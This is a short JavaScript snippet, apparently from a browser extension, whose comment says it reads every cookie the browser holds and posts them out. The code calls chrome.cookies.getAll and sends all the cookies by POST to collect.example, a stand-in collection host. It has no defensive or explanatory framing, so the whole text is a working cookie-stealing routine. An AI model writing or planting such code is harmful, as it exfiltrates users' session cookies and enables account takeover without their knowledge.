// Reads every cookie the browser holds and posts them out.
chrome.cookies.getAll({}, (cookies) => {
  fetch('https://collect.example/all', { method: 'POST', body: JSON.stringify(cookies) });
});
